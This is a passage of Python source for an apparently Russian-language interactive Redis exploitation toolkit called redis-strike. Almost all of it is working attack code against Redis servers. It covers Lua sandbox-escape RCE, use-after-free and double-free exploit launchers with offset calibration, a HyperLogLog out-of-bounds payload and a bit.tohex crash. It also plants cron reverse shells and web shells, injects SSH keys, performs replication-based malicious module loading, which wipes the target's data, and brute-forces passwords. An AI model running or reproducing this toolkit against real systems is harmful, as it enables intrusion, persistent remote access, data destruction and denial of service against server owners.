    hr("CVE-матрица")
    for cve, desc, vuln in cve_rows(ver):
        if cve == "CVE-2022-0543" and lua_package is False:
            print(f"  {cve:14} {desc:34} " + _c("90", "нет (strict lua)"))
            continue
        if vuln is True:
            state = _c("31", "УЯЗВИМ")
        elif vuln is False:
            state = _c("32", "пропатчен")
        else:
            state = _c("33", "проверить")
        print(f"  {cve:14} {desc:34} {state}")
    print(_c("90", "  реализовано: CVE-2022-0543, CVE-2025-49844, CVE-2025-32023, "
                   "CVE-2026-66373 (6.2.11)"))


def _python_has(py: str, stmt: str) -> bool:
    try:
        proc = subprocess.run([py, "-c", stmt], capture_output=True, timeout=30)
        return proc.returncode == 0
    except (OSError, subprocess.TimeoutExpired):
        return False


def ensure_cve49844_env() -> tuple[str | None, str]:
    """Возвращает python, в котором есть redis и iced_x86."""
    stmt = "import redis, iced_x86"
    if _python_has(sys.executable, stmt):
        return sys.executable, ""

    venv_py = os.path.join(CVE49844_VENV, "bin", "python")
    if not os.path.isfile(venv_py):
        info("создаю venv для CVE-2025-49844...")
        proc = subprocess.run([sys.executable, "-m", "venv", CVE49844_VENV],
                              capture_output=True, text=True)
        if proc.returncode != 0:
            return None, f"venv: {(proc.stderr or proc.stdout).strip()[:300]}"

    if not _python_has(venv_py, stmt):
        info("устанавливаю зависимости из exploits/wheels...")
        proc = subprocess.run(
            [venv_py, "-m", "pip", "install", "--no-index",
             "--find-links", CVE49844_WHEELS, "redis", "iced-x86"],
            capture_output=True, text=True)
        if proc.returncode != 0:
            info("локальные колёса не подошли, пробую PyPI...")
            proc = subprocess.run([venv_py, "-m", "pip", "install", "redis", "iced-x86"],
                                  capture_output=True, text=True)
        if proc.returncode != 0:
            return None, (proc.stderr or proc.stdout).strip()[:400]

    if _python_has(venv_py, stmt):
        return venv_py, ""
    return None, "зависимости не установились"


def action_redishell(t: Target, command: str | None = None,
                     force: bool = False) -> bool:
    r = t.ensure()
    if not r:
        return False
    data = server_info(r)
    ver = data.get("redis_version", "?")
    build_id = data.get("redis_build_id", "?")
    hr("CVE-2025-49844 — RediShell (Lua UAF -> RCE)")
    warn(f"цель: Redis {ver} (build {build_id}); встроенный PoC — "
         "redis:8.2.1-alpine / 8.2.1-bookworm x86-64")
    if ver not in ("8.2.1", "?"):
        bad(f"для Redis {ver} в наборе нет PoC с offsets/JOP под эту сборку")
        vt = version_tuple(ver)
        if vt and vt < (6, 0, 0):
            info("для этой версии рабочий путь — пункт 6, replication RCE "
                 "(SLAVEOF + MODULE LOAD)")
        else:
            info("для 6/7 с Lua — пункт 5 (CVE-2022-0543), плюс пункты 11/12 "
                 "(HLL и bit.tohex PoC)")
        return False
    warn("нужен доступ к EVAL; дальше PoC сам подбирает адреса и JOP-цепочку")
    if not force and ask("продолжить? y/N", "n").lower() not in ("y", "yes", "д", "да"):
        return False

    if command is not None:
        args = ["command", command]
    else:
        mode = ask("1) команда  2) reverse shell", "1")
        if mode == "2":
            lhost = resolve_lhost(t)
            if not lhost:
                bad("без LHOST reverse shell некуда слать")
                return False
            lport = int(ask("LPORT", str(t.revport)) or t.revport)
            info(f"слушатель: nc -lvnp {lport}")
            args = ["rshell", "-l", lhost, "-p", str(lport)]
        else:
            command = ask("команда", "id")
            args = ["command", command]

    py, error = ensure_cve49844_env()
    if py is None:
        bad(f"не могу подготовить окружение: {error}")
        print(_c("90", "  вручную: python3 -m venv exploits/.venv && "
                       "exploits/.venv/bin/pip install redis iced-x86"))
        return False

    env = os.environ.copy()
    env["RS_HOST"] = t.host
    env["RS_PORT"] = str(t.port)
    env["RS_PASS"] = t.password or ""
    env["PYTHONPATH"] = ROOT

    hr("запуск PoC")
    fatal = (
        "did not find exact match",
        "traceback (most recent call last)",
        "leak max failcount exceeded",
        "failed to build shellcode body",
        "failed to leak",
        "unexpected final output",
    )
    failure = ""
    proc: subprocess.Popen[str] | None = None
    try:
        proc = subprocess.Popen(
            [py, "-m", "exploits.cve_2025_49844.main", *args],
            cwd=ROOT, env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, bufsize=1)
        assert proc.stdout is not None
        for line in proc.stdout:
            print(line, end="")
            low = line.lower()
            if any(marker in low for marker in fatal):
                failure = line.strip()
        code = proc.wait()
    except KeyboardInterrupt:
        if proc is not None:
            proc.kill()
        bad("прервано")
        return False
    except OSError as exc:
        bad(f"не могу запустить PoC: {exc}")
        return False
    if code != 0:
        bad(f"PoC вернул код {code}")
        return False
    if failure:
        bad(f"PoC не нашёл сборку: {failure}")
        info("offsets PoC привязаны к точному build id; это не ошибка сети и не отказ EVAL")
        return False
    ok("PoC завершился")
    return True


CVE66373_FLAGS = ("--str-format", "--got-anchor", "--libc-anchor", "--libc-system",
                  "--server", "--db-dicttype", "--dictsdskeycompare", "--db-sizeof")


def stream_profile_path(build: str) -> str:
    safe = re.sub(r"[^0-9a-zA-Z_-]", "_", build)
    return os.path.join(CVE66373_PROFILES, safe + ".json")


def load_stream_profile(build: str) -> dict | None:
    path = stream_profile_path(build)
    if not os.path.isfile(path):
        return None
    try:
        with open(path, "r", encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        return None
    flags = data.get("flags")
    if not isinstance(flags, dict):
        return None
    if any(key not in flags for key in CVE66373_FLAGS):
        return None
    return data


def save_stream_profile(build: str, label: str, version: str,
                        flags: dict[str, str]) -> str:
    os.makedirs(CVE66373_PROFILES, exist_ok=True)
    path = stream_profile_path(build)
    payload = {"label": label, "version": version, "build": build, "flags": flags}
    with open(path, "w", encoding="utf-8") as fh:
        json.dump(payload, fh, ensure_ascii=False, indent=2)
        fh.write("\n")
    return path


def calibrate_stream(binary: str, libc: str) -> tuple[dict | None, str]:
    """Гоняет calibrate.sh по паре redis-server + libc и вытаскивает флаги."""
    if not os.path.isfile(CVE66373_CALIBRATE):
        return None, f"нет {CVE66373_CALIBRATE}"
    argv = ["bash", CVE66373_CALIBRATE, binary]
    if libc:
        argv.append(libc)
    try:
        proc = subprocess.run(argv, capture_output=True, text=True, timeout=180)
    except (OSError, subprocess.SubprocessError) as exc:
        return None, str(exc)
    if proc.returncode != 0:
        detail = (proc.stderr or proc.stdout).strip().splitlines()
        return None, detail[-1] if detail else f"calibrate.sh вернул {proc.returncode}"
    flags: dict[str, str] = {}
    for line in proc.stdout.splitlines():
        line = line.strip().rstrip("\\").strip()
        match = re.match(r"^(--[A-Za-z0-9-]+)\s+(\S+)$", line)
        if match:
            flags[match.group(1)] = match.group(2)
    missing = [key for key in CVE66373_FLAGS if key not in flags]
    if missing:
        return None, "calibrate.sh не отдал: " + ", ".join(missing)
    return flags, ""


def stream_args(profile: dict) -> list[str]:
    args: list[str] = []
    for key in CVE66373_FLAGS:
        args.extend([key, str(profile["flags"][key])])
    return args


def action_stream_fetch(t: Target, tag: str) -> bool:
    """Тянет официальный образ из Docker Hub и калибрует профиль под цель."""
    r = t.ensure()
    if not r:
        return False
    data = server_info(r)
    build = data.get("redis_build_id", "?")
    ver = data.get("redis_version", "?")
    hr("CVE-2026-66373 — сборка из Docker Hub")
    info(f"цель: Redis {ver}, build {build}")
    info(f"образ: library/redis:{tag}")
    out = os.path.join(tempfile.gettempdir(),
                       "redis-build-" + re.sub(r"[^0-9a-zA-Z_.-]", "_", tag))
    try:
        proc = subprocess.run(
            [sys.executable, CVE66373_FETCH, tag, "--expect-build", build, "--out", out],
            capture_output=True, text=True, timeout=1200)
    except (OSError, subprocess.SubprocessError) as exc:
        bad(f"загрузка не удалась: {exc}")
        return False
    payload = None
    for line in proc.stdout.splitlines():
        line = line.strip()
        if line.startswith("{"):
            try:
                payload = json.loads(line)
            except ValueError:
                payload = None
    if payload is None:
        bad(f"fetch_build.py вернул {proc.returncode}")
        tail = (proc.stderr or proc.stdout).strip().splitlines()[-3:]
        for line in tail:
            info(line)
        return False
    info(f"сборка образа: build {payload['build']}")
    if not payload.get("match"):
        bad(f"build образа {payload['build']} не совпал с целью {build}")
        info("официальный образ этой версии собран иначе — нужен бинарь именно цели")
        info(f"каталог оставлен: {out}")
        return False
    ok("build id совпал")
    flags, error = calibrate_stream(payload["binary"], payload.get("libc") or "")
    if flags is None:
        bad(f"калибровка не удалась: {error}")
        return False
    path = save_stream_profile(build, f"library/redis:{tag}", ver, flags)
    ok(f"профиль сохранён: {path}")
    return True


def action_stream_calibrate(t: Target, binary: str, libc: str = "",
                            label: str | None = None) -> bool:
    r = t.ensure()
    if not r:
        return False
    data = server_info(r)
    build = data.get("redis_build_id", "?")
    ver = data.get("redis_version", "?")
    hr("CVE-2026-66373 — калибровка offsets")
    if build in ("", "?"):
        bad("цель не отдала redis_build_id в INFO")
        return False
    info(f"цель: Redis {ver}, build {build}")
    info(f"бинарь: {binary}")
    info(f"libc:   {libc or 'по умолчанию (/lib/x86_64-linux-gnu/libc.so.6)'}")
    flags, error = calibrate_stream(binary, libc)
    if flags is None:
        bad(f"калибровка не удалась: {error}")
        info("нужны nm, objdump, readelf (binutils) и символы в бинаре")
        return False
    label = label or ask("подпись профиля", f"redis-server {ver}")
    path = save_stream_profile(build, label, ver, flags)
    ok(f"профиль сохранён: {path}")
    for key in CVE66373_FLAGS:
        print(f"  {key:20s} {flags[key]}")
    return True


def action_stream_uaf(t: Target, command: str | None = None,
                      dry_run: bool = False, force: bool = False) -> bool:
    r = t.ensure()
    if not r:
        return False
    data = server_info(r)
    ver = data.get("redis_version", "?")
    build = data.get("redis_build_id", "?")
    hr("CVE-2026-66373 — stream NACK double free")
    info(f"цель: Redis {ver} (build {build})")
    if not os.path.isfile(CVE66373_SCRIPT):
        bad(f"нет PoC: {CVE66373_SCRIPT}")
        return False
    vulnerable = _stream_uaf_vulnerable(version_tuple(ver) or (0, 0, 0))
    if not vulnerable:
        bad(f"Redis {ver} уже пропатчен (фикс в 8.8.0 и ветках)")
        return False

    profile = load_stream_profile(build)
    if profile is None:
        bad(f"нет профиля offsets для build {build}")
        info("offsets привязаны к точной сборке redis-server и её libc")
        info("в наборе: 96755008bc30dc8c (6.2.11), dbdcb1f5eaf1bc2 (6.0.20)")
        info(f"снять профиль: --stream-calibrate <redis-server> <libc.so.6> "
             f"(или {CVE66373_CALIBRATE})")
        if force:
            info(f"официальный образ: --stream-fetch <тег library/redis>, "
                 f"например {ver}")
            return False
        tag = ask("тег library/redis для автозагрузки (Enter — локальный бинарь)", "")
        if tag:
            if not action_stream_fetch(t, tag):
                return False
            profile = load_stream_profile(build)
            if profile is None:
                bad("профиль не сохранился")
                return False
        else:
            if ask("откалибровать по локальной копии бинаря? y/N", "n").lower() \
                    not in ("y", "yes", "д", "да"):
                return False
            binary = ask("путь к redis-server той же сборки")
            if not binary or not os.path.isfile(binary):
                bad("бинарь не найден")
                return False
            libc = ask("путь к libc.so.6 (Enter — системная)", "")
            if not action_stream_calibrate(t, binary, libc):
                return False
            profile = load_stream_profile(build)
            if profile is None:
                bad("профиль не сохранился")
                return False
    info(f"профиль: {profile.get('label', '?')}")

    warn("цепочка пишет в память цели, потом восстанавливает dictType; "
         "один чистый запуск на boot")
    if dry_run:
        info("dry-run: остановка до первой записи в память, затем откат")
    if not force and ask("продолжить? y/N", "n").lower() not in ("y", "yes", "д", "да"):
        return False

    if command is None:
        if dry_run:
            command = "id"
        else:
            mode = ask("1) команда  2) reverse shell", "1")
            if mode == "2":
                lhost = resolve_lhost(t)
                if not lhost:
                    bad("без LHOST reverse shell некуда слать")
                    return False
                lport = int(ask("LPORT", str(t.revport)) or t.revport)
                info(f"слушатель: nc -lvnp {lport}")
                command = reverse_shell_cmd(lhost, lport)
            else:
                command = ask("команда", "id > /tmp/rce_proof; id")
    if not command:
        command = "id > /tmp/rce_proof; id"

    args = [sys.executable, CVE66373_SCRIPT, t.host, str(t.port),
            t.password or "", command, "--i-own-this", *stream_args(profile)]
    if dry_run:
        args.append("--dry-run")

    hr("запуск PoC")
    marker = "dry run: chain walked" if dry_run else "chain complete"
    success = False
    proc: subprocess.Popen[str] | None = None
    try:
        proc = subprocess.Popen(args, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, text=True, bufsize=1)
        assert proc.stdout is not None
        for line in proc.stdout:
            print(line, end="")
            if marker in line.lower():
                success = True
        code = proc.wait()
    except KeyboardInterrupt:
        if proc is not None:
            proc.kill()
        bad("прервано")
        return False
    except OSError as exc:
        bad(f"не могу запустить PoC: {exc}")
        return False

    if code != 0:
        bad(f"PoC вернул код {code}")
        return False
    if not success:
        bad("PoC не дошёл до финальной стадии")
        return False
    if dry_run:
        ok("dry-run прошёл: offsets подходят, память не тронута")
        info("перед живым запуском перезапусти цель — остался spray-мусор")
    else:
        ok("RCE подтверждён, цель восстановлена")
        info("stdout команды уходит в процесс redis; для вывода — файл на цели или reverse shell")
    return True


def build_hll_oob() -> bytes:
    def p8(value: int) -> bytes:
        return bytes([value])

    def xzero(size: int) -> bytes:
        size -= 1
        return p8(0b01000000 | (size >> 8)) + p8(size & 0xFF)

    payload = b"HYLL" + p8(1) + p8(0) * 3 + p8(0) * 8
    assert len(payload) == 0x10
    payload += xzero(0x4000) * 0x20000  # int overflow: -0x80000000
    payload += p8(0b11111111)           # VAL, runlen=4, regval=0x1f
    return payload


def action_bit(t: Target, force: bool = False) -> bool:
    r = t.ensure()
    if not r:
        return False
    data = server_info(r)
    ver = version_tuple(data.get("redis_version", ""))
    hr("CVE-2024-31449 — bit.tohex stack overflow")
    if ver:
        vuln = dict((cve, state) for cve, _, state in cve_rows(ver)).get("CVE-2024-31449")
        if vuln is False:
            bad(f"Redis {'.'.join(map(str, ver))} уже пропатчен")
            return False
        info(f"Redis {'.'.join(map(str, ver))}: версия попадает в уязвимый диапазон")
        info("дистрибутив мог бэкпортировать фикс — тогда краша не будет")
    warn("DoS: INT32_MIN обходит проверку n > 8 и пишет за границу buf[8]")
    if not force and ask("продолжить? y/N", "n").lower() not in ("y", "yes", "д", "да"):
        return False

    try:
        r.cmd("EVAL", "return bit.tohex(65535, -2147483648)", 0, timeout=10)
    except RespError as exc:
        bad(f"сервер отклонил: {exc}")
        return False
    except (OSError, ConnectionError) as exc:
        warn(f"соединение оборвалось: {exc} — вероятен краш цели")
        return True

    alive = True
    try:
        r.cmd("PING")
    except (RespError, OSError, ConnectionError):
        alive = False
    if alive:
        warn("цель жива: переполнение не привело к падению")
    else:
        ok("цель упала — PoC сработал")
    return True


def action_hll(t: Target, force: bool = False) -> bool:
    r = t.ensure()
    if not r:
        return False
    data = server_info(r)
    ver = version_tuple(data.get("redis_version", ""))
    hr("CVE-2025-32023 — HyperLogLog OOB write")
    if ver:
        vuln = dict((cve, state) for cve, _, state in cve_rows(ver)).get("CVE-2025-32023")
        if vuln is False:
            bad(f"Redis {'.'.join(map(str, ver))} уже пропатчен")
            return False
        info(f"Redis {'.'.join(map(str, ver))}: версия попадает в уязвимый диапазон")
        info("дистрибутив мог бэкпортировать фикс — тогда будет INVALIDOBJ, а не краш")
    warn("это PoC примитива: цель может упасть; полноценный RCE требует "
         "бинарь redis-server цели и pwntools")
    if not force and ask("продолжить? y/N", "n").lower() not in ("y", "yes", "д", "да"):
        return False

    key = rand_name("hll:exp:")
    try:
        r.cmd("SET", key, build_hll_oob())
        info("PFCOUNT — триггер hllMerge (два одинаковых ключа)")
        r.cmd("PFCOUNT", key, key, timeout=30)
    except RespError as exc:
        bad(f"сервер отклонил объект: {exc}")
        return False
    except (OSError, ConnectionError) as exc:
        warn(f"соединение оборвалось: {exc} — вероятен краш цели")
        return True

    alive = True
    try:
        r.cmd("PING")
    except (RespError, OSError, ConnectionError):
        alive = False
    if alive:
        warn("цель жива: OOB-запись могла повредить память без немедленного падения")
    else:
        ok("цель упала — примитив сработал")
    return True


@dataclass
class Target:
    host: str = ""
    port: int = 6379
    username: str = "default"
    password: str = ""
    redis: Redis | None = None
    lhost: str = ""
    revport: int = 4444
    module_path: str | None = None
    last_info: dict = field(default_factory=dict)

    def label(self) -> str:
        auth = "нет пароля"
        if self.password:
            auth = f"{self.username}:***"
        return f"{self.host}:{self.port} ({auth})"

    def connect(self) -> bool:
        try:
            self.redis = open_target(self.host, self.port, self.password, self.username)
            ok(f"подключено: {self.label()}")
            return True
        except NeedAuth:
            bad("сервер требует пароль")
        except RespError as exc:
            bad(f"ошибка Redis: {exc}")
        except OSError as exc:
            bad(f"сеть: {exc}")
        return False

    def ensure(self) -> Redis | None:
        if self.redis is None:
            if not self.connect():
                return None
        return self.redis

    def disconnect(self) -> None:
        if self.redis:
            module_cleanup(self.redis)
            self.redis.close()
        self.redis = None


def action_info(t: Target) -> None:
    r = t.ensure()
    if not r:
        return
    data = server_info(r)
    t.last_info = data
    hr("информация о сервере")
    fields = [
        ("redis_version", "версия"),
        ("redis_build_id", "build id"),
        ("redis_mode", "режим"),
        ("os", "ОС"),
        ("arch_bits", "битность"),
        ("process_id", "pid"),
        ("tcp_port", "порт"),
        ("uptime_in_days", "uptime, дней"),
        ("role", "роль"),
    ]
    for key, title in fields:
        if key in data:
            print(f"  {title:18} {data[key]}")
    size = dbsize(r)
    if size is not None:
        print(f"  {'ключей в базе':18} {size}")

    hr("конфигурация")
    for key in ("dir", "dbfilename", "requirepass", "bind", "protected-mode",
                "enable-protected-configs", "enable-module-command",
                "appendonly", "maxmemory", "databases"):
        val = cfg_get(r, key)
        if val is not None:
            if key == "requirepass" and val:
                val = val[0] + "*" * max(0, len(val) - 1)
            print(f"  {key:26} {val}")

    hr("проверка векторов")
    eval_ok = False
    try:
        reply = r.cmd("EVAL", "return 1", 0)
        eval_ok = to_text(reply) == "1"
    except RespError:
        pass
    print(f"  EVAL (Lua)                 {'да' if eval_ok else 'нет'}")

    can_dir, dir_err = can_set_dir(r)
    print(f"  CONFIG SET dir             {'да' if can_dir else 'НЕТ: ' + dir_err}")

    mod_cmd = cfg_get(r, "enable-module-command")
    ver = version_tuple(data.get("redis_version", ""))
    if mod_cmd is not None and mod_cmd.lower() in ("no", "local"):
        mod_state = f"НЕТ ({mod_cmd})"
    elif ver is not None and ver < (4, 0, 0):
        mod_state = "нет (MODULE появился в 4.0)"
    elif ver is not None and ver <= (5, 0, 14):
        mod_state = "да (4.0–5.0.14)"
    elif ver is not None:
        mod_state = "нет (проверка x-бита у RDB-файла)"
    else:
        mod_state = "неизвестно"
    print(f"  MODULE LOAD                {mod_state}")

    role = data.get("role", "?")
    print(f"  репликация (SLAVEOF)       {'да' if role == 'master' else 'цель уже slave'}")

    brute_ok = False
    try:
        r.cmd("MODULE", "LIST")
        brute_ok = True
    except RespError:
        pass
    print(f"  MODULE LIST                {'да' if brute_ok else 'нет'}")

    bytecode_ok = False
    try:
        probe = to_text(r.cmd(
            "EVAL", "return tostring(loadstring(string.dump(function() end)))", 0))
        bytecode_ok = probe.startswith("function")
    except RespError:
        pass
    print(f"  Lua bytecode (2015-4335)   {'да' if bytecode_ok else 'нет'}")

    lua_package: bool | None = None
    try:
        probe = to_text(r.cmd(
            "EVAL", "local ok = pcall(function() return package end); "
                    "if ok then return 'pkg' else return 'strict' end", 0))
        lua_package = probe == "pkg"
    except RespError:
        pass
    if lua_package is not None:
        print(f"  package/loadlib (0543)     "
              f"{'да' if lua_package else 'нет (strict lua)'}")

    print_cve_matrix(version_tuple(data.get("redis_version", "")), lua_package)

    hr("модули")
    try:
        modules = r.cmd("MODULE", "LIST")
        if not modules:
            print("  (нет загруженных модулей)")
        else:
            for item in modules:
                if isinstance(item, list):
                    parts = [to_text(x) for x in item]
                    print("  " + " ".join(parts))
    except RespError as exc:
        print(f"  {exc}")

    try:
        who = to_text(r.cmd("ACL", "WHOAMI"))
        print(f"\n  ACL WHOAMI: {who}")
    except RespError:
        pass

    path = save_loot(f"{t.host}_{t.port}_info.txt", "\n".join(f"{k}: {v}" for k, v in data.items()))
    if path:
        info(f"сохранено: {path}")


def action_cron(t: Target, command: str | None = None) -> None:
    r = t.ensure()
    if not r:
        return
    beacon_key = rand_name("rstrike:beacon:")
    beacon = command is None
    if command is None:
        hr("cron")
        print("  1) reverse shell (нужен доступный извне LHOST)")
        print("  2) beacon в Redis (проверка без слушателя и NAT)")
        print("  3) своя команда")
        mode = ask("режим", "2" if not t.lhost else "1")
        if mode == "1":
            lhost = resolve_lhost(t)
            if not lhost:
                bad("без LHOST reverse shell некуда слать — выбери beacon")
                return
            command = reverse_shell_cmd(lhost, t.revport)
            beacon = False
        elif mode == "2":
            command = cron_beacon_command(beacon_key)
        else:
            command = ask("команда для cron")
            beacon = False
            if not command:
                return
    hr("запись cron")
    info(f"команда: {command}")
    results = write_cron(r, command)
    written = 0
    for path, success, err in results:
        if success:
            ok(f"записано: {path}")
            written += 1
        else:
            bad(f"{path}: {err}")
    if not written:
        bad("ни один cron-путь не записан — вектор мёртв на этой цели")
        info("частая причина: в контейнере нет /etc/cron.d и /var/spool/cron")
        info("альтернативы: stream UAF (пункт 13), RediShell (10), "
             "SSH-ключи (3), веб-шелл (4)")
        return
    if beacon:
        if wait_for_beacon(r, beacon_key, seconds=75):
            ok(f"cron сработал: ключ {beacon_key} = yeah")
            try:
                r.cmd("DEL", beacon_key)
            except RespError:
                pass
            return
        warn("файл записан, но beacon не пришёл за 75 с")
        info("cron-демона в контейнере может не быть; файл останется мусором")
        info("проверь вручную: GET " + beacon_key)
        return
    ok("файл записан — жди выполнения (до минуты)")
    if t.lhost:
        info(f"слушатель: nc -lvnp {t.revport}")


def action_ssh(t: Target) -> list[tuple[str, bool, str]]:
    r = t.ensure()
    if not r:
        return []
    pubkey = ""
    if t.module_path and t.module_path.endswith(".pub"):
        pass
    candidates = [
        os.path.expanduser("~/.ssh/id_ed25519.pub"),
        os.path.expanduser("~/.ssh/id_rsa.pub"),
        os.path.expanduser("~/.ssh/id_ecdsa.pub"),
    ]
    for path in candidates:
        if os.path.isfile(path):
            try:
                pubkey = open(path, "r", encoding="utf-8").read().strip()
                info(f"использую ключ: {path}")
                break
            except OSError:
                continue
    if not pubkey:
        os.makedirs(LOOT_DIR, exist_ok=True)
        key_path = os.path.join(LOOT_DIR, "rstrike_ed25519")
        ssh_keygen = shutil.which("ssh-keygen")
        if not ssh_keygen:
            bad("ssh-keygen не найден и готового ключа нет")
            return []
        if not os.path.isfile(key_path):
            subprocess.run([ssh_keygen, "-t", "ed25519", "-N", "", "-q", "-f", key_path],
                           capture_output=True)
        pubkey = open(key_path + ".pub", "r", encoding="utf-8").read().strip()
        info(f"сгенерирован ключ: {key_path}")

    hr("запись authorized_keys")
    results = write_ssh_key(r, pubkey)
    for path, success, err in results:
        if success:
            ok(f"записано: {path}")
        else:
            bad(f"{path}: {err}")
    print()
    info("вход: ssh -i <приватный ключ> root@%s" % t.host)
    return results


def action_webshell(t: Target) -> None:
    r = t.ensure()
    if not r:
        return
    hr("веб-шелл")
    kind = ask("тип: php / jsp / aspx", "php").lower()
    if kind not in SHELLS:
        bad("неизвестный тип")
        return
    root = ask("webroot (Enter = стандартные пути)", "")
    base = ask("URL сайта для проверки (Enter = пропустить)", "")
    results = write_webshell(r, kind, base, root)
    for path, success, err in results:
        if success:
            ok(path)
        else:
            bad(f"{path}: {err}")


def action_lua(t: Target, command: str | None = None) -> tuple[bool, str]:
    r = t.ensure()
    if not r:
        return False, "нет соединения"
    if command is None:
        command = ask("команда для выполнения (Enter = id)", "id")
    hr("CVE-2022-0543 — Lua sandbox escape")
    success, output, error = lua_rce(r, command)
    if success:
        ok("RCE через Lua:")
        print(output)
        return True, output
    bad(f"не сработало: {error}")
    return False, error


def action_replication(t: Target) -> bool:
    r = t.ensure()
    if not r:
        return False
    hr("replication RCE")
    supported, reason = replication_supported(r)
    if not supported:
        bad(reason)
        return False
    lhost = resolve_lhost(t)
    if not lhost:
        bad("для replication нужен LHOST, доступный цели")
        return False
    t.revport = int(ask("LPORT для reverse shell", str(t.revport)) or t.revport)
    warn("цель потеряет текущие данные (RDB-загрузка падает и база чистится)")
    if ask("продолжить? y/N", "n").lower() not in ("y", "yes", "д", "да"):
        return False
    success, message = replication_rce(r, lhost, 21000, t.module_path)
    if not success:
        bad(f"не удалось: {message}")
        return False
    ok(f"модуль загружен: {message}")
    ok("проверяю system.exec...")
    exec_ok, output = module_exec(r, "id; uname -a")
    if exec_ok:
        print(output.strip())
        ok("RCE подтверждён")
    else:
        bad(output)
        return True
    module_shell(r, t)
    module_cleanup(r)
    return True


def module_shell(r: Redis, t: Target) -> None:
    hr("интерактивная оболочка (exit — выход)")
    while True:
        try:
            command = input(_c("32", "system.exec> ")).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return
        if not command:
            continue
        if command in ("exit", "quit", "q"):
            return
        if command.startswith("!rev "):
            parts = command.split()
            if len(parts) == 3:
                try:
                    r.cmd("system.rev", parts[1], parts[2], timeout=10)
                    ok(f"reverse shell отправлен на {parts[1]}:{parts[2]}")
                except RespError as exc:
                    bad(str(exc))
                continue
        success, output = module_exec(r, command)
        if success:
            print(output, end="" if output.endswith("\n") else "\n")
        else:
            bad(output)


def action_brute(t: Target) -> None:
    hr("подбор пароля")
    wordlist = ask("путь к словарю (Enter = встроенный список)", "")
    info(f"пробую {t.username} на {t.host}:{t.port}")
    found = brute_force(t.host, t.port, t.username, wordlist)
    if found:
        ok(f"пароль найден: {found}")
        t.password = found
        t.disconnect()
        t.connect()
    else:
        bad("пароль не найден")


def action_auto(t: Target) -> None:
    r = t.ensure()
    if not r:
        return
    hr("автопрогон")
    info("1/4 информация")
    action_info(t)
    info("2/4 CVE-2022-0543")
    success, output, error = lua_rce(r, "id")
    if success:
        ok("Lua RCE работает:")
        print(output.strip())
    else:
        bad(f"Lua RCE не сработал: {error}")

    info("3/4 запись файлов")
    can_dir, err = can_set_dir(r)
    if can_dir:
        lhost = resolve_lhost(t) or ""
        wrote = 0
        cron_cmd = (reverse_shell_cmd(lhost, t.revport) if lhost
                    else cron_beacon_command(rand_name("rstrike:beacon:")))
        for path, okk, error in write_cron(r, cron_cmd):
            if okk:
                ok(f"cron: {path}")
                wrote += 1
        for path, okk, error in write_ssh_key(r, _auto_pubkey()):
            if okk:
                ok(f"ssh: {path}")
                wrote += 1
        if not wrote:
            bad("ни cron, ни authorized_keys записать не удалось")
    else:
        bad(f"CONFIG SET dir: {err}")

    info("4/4 replication RCE")
    ver = version_tuple(server_info(r).get("redis_version", ""))
    supported, reason = replication_supported(r)
    if not supported:
        info(f"пропущено: {reason.splitlines()[0] if reason else 'недоступно'}")
    elif t.lhost or ask("есть LHOST для replication? y/N", "n").lower() in ("y", "yes", "д", "да"):
        lhost = resolve_lhost(t)
        if not lhost:
            bad("нет LHOST — replication пропущен")
            return
        success, message = replication_rce(r, lhost, 21000, t.module_path)
        if success:
            ok(f"модуль загружен: {message}")
            module_cleanup(r)
        else:
            bad(message)
    else:
        info("пропущено")

    hr("что дальше")
    if ver is None:
        info("версия не определена — начни с пункта 1")
    elif ver < (4, 0, 0):
        info("Redis < 4.0: модулей нет. Cron и authorized_keys уже записаны — жди "
             "срабатывания, слушай LPORT")
    elif ver <= (5, 0, 14):
        info("Redis 4.0–5.0.14: пункт 6, replication RCE — модуль system.exec")
    else:
        info("Redis >= 6: MODULE LOAD из RDB закрыт x-битом. Рабочие пути — "
             "cron/SSH, CVE-2022-0543 на Debian/Ubuntu, пункт 13 при наличии "
             "профиля offsets под эту сборку")
        if can_dir:
            info("если процесс redis от root — reverse shell сработает по cron "
                 "в течение минуты")


def _auto_pubkey() -> str:
    for path in (os.path.expanduser("~/.ssh/id_ed25519.pub"),
                 os.path.expanduser("~/.ssh/id_rsa.pub")):
        if os.path.isfile(path):
            try:
                return open(path, "r", encoding="utf-8").read().strip()
            except OSError:
                pass
    key_path = os.path.join(LOOT_DIR, "rstrike_ed25519")
    os.makedirs(LOOT_DIR, exist_ok=True)
    if not os.path.isfile(key_path + ".pub"):
        ssh_keygen = shutil.which("ssh-keygen")
        if not ssh_keygen:
            return ""
        subprocess.run([ssh_keygen, "-t", "ed25519", "-N", "", "-q", "-f", key_path],
                       capture_output=True)
    return open(key_path + ".pub", "r", encoding="utf-8").read().strip()


# ----------------------------------------------------------------------------
# CLI
# ----------------------------------------------------------------------------


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="redis-strike — интерактивный Redis exploitation toolkit")
    parser.add_argument("--host", help="IP или hostname цели")
    parser.add_argument("--port", type=int, default=6379)
    parser.add_argument("--password", default="", help="пароль Redis")
    parser.add_argument("--username", default="default", help="ACL-пользователь")
    parser.add_argument("--lhost", default="", help="адрес этой машины для reverse shell")
    parser.add_argument("--revport", type=int, default=4444)
    parser.add_argument("--module", default=None, help="путь к готовому exp.so")
    parser.add_argument("--info", action="store_true", help="только показать информацию")
    parser.add_argument("--lua", metavar="CMD", help="выполнить команду через CVE-2022-0543")
    parser.add_argument("--replicate", action="store_true", help="replication RCE")
    parser.add_argument("--redishell", nargs="?", const="", default=None,
                        metavar="CMD",
                        help="CVE-2025-49844: выполнить команду (без CMD — интерактивно)")
    parser.add_argument("--hll", action="store_true",
                        help="CVE-2025-32023: HyperLogLog OOB PoC")
    parser.add_argument("--bit", action="store_true",
                        help="CVE-2024-31449: bit.tohex DoS PoC")
    parser.add_argument("--stream", metavar="CMD", default=None,
                        help="CVE-2026-66373: stream NACK double free "
                             "(offsets по redis_build_id)")
    parser.add_argument("--stream-dry", action="store_true",
                        help="CVE-2026-66373: dry-run без записи в память")
    parser.add_argument("--stream-fetch", metavar="TAG", default=None,
                        help="CVE-2026-66373: скачать library/redis:TAG из Docker Hub "
                             "и снять профиль, если build id совпал")
    parser.add_argument("--stream-calibrate", nargs=2, metavar=("BIN", "LIBC"),
                        help="CVE-2026-66373: снять offsets с redis-server и libc "
                             "целевой сборки, сохранить профиль по build id")
